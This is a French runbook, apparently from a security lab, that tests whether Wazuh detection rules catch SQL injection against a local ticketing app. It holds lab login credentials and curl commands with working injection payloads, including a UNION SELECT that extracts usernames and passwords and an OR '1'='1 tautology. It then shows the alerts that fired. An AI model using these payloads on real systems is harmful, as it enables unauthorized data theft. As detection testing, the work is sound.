## Runbook - Injection SQL

### 1. Commandes jouées

```bash
./scripts/attack_sql_injection.sh
```

Détail : authentification (`admin@supportdesk.local` / `Admin_123`), puis :

Injection dans le corps (`POST /tickets/search`, paramètre `search`, utilisé dans un `LIKE`) :
```bash
curl -s -b cookies.txt -X POST http://localhost:8080/tickets/search \
  --data-urlencode "search=x' UNION SELECT id,username,password,null,null,null,null,null,null FROM users--"
```

Injection dans un paramètre URL (`GET /tickets?status=`, utilisé dans un `WHERE`) :
```bash
curl -s -b cookies.txt -G http://localhost:8080/tickets \
  --data-urlencode "status=open' OR '1'='1"
```

### 2. Logs observés

- `POST /tickets/search` : `event_type: server_error`, `status_code: 500`, `message: "SELECTs to the left and right of UNION do not have the same number of result columns"`. Le payload complet est visible dans `body`. Cette erreur SQL confirme que l'injection est exploitable (nombre de colonnes à ajuster pour une extraction complète).
- `GET /tickets?status=...` : `event_type: http_request`, `status_code: 200`, payload visible dans `query`.

### 3. Alerte reçue

| Champ | Valeur | Règle |
|---|---|---|
| Règle ID | 100202 | corps de requête |
| Sévérité | 9 | |
| Description | Sentinel X : tentative d'injection SQL détectée dans POST body depuis 198.51.100.23 | |
| Règle ID | 100201 | paramètre URL |
| Sévérité | 9 | |
| Description | Sentinel X : tentative d'injection SQL détectée dans URL query depuis 198.51.100.23 | |
| MITRE | T1190 - Exploit Public-Facing Application | |
| Délai de détection | Immédiat (premier événement) | |

### 4. Résultat

| Étape | Résultat |
|---|---|
| Logs générés | OK |
| Règle 100201 déclenchée (query) | OK |
| Règle 100202 déclenchée (body) | OK |
| Alerte visible dans le dashboard Wazuh | A confirmer par capture d'écran |

### 5. Modifications éventuelles de la règle ou du seuil

Aucune modification nécessaire, les deux règles se déclenchent dès le premier événement.

Correction apportée : le plan d'attaque initial visait `/products` et `/items`, qui n'existent pas dans l'application. Les endpoints réellement vulnérables sont `POST /tickets/search` et `GET /tickets?status=` (tous deux nécessitent une authentification préalable). Le plan d'attaque a été mis à jour en conséquence.

Point d'attention relevé : le champ `user` est renseigné (`admin`) ici car l'utilisateur est authentifié, contrairement au cas de la force brute où il reste `null`.
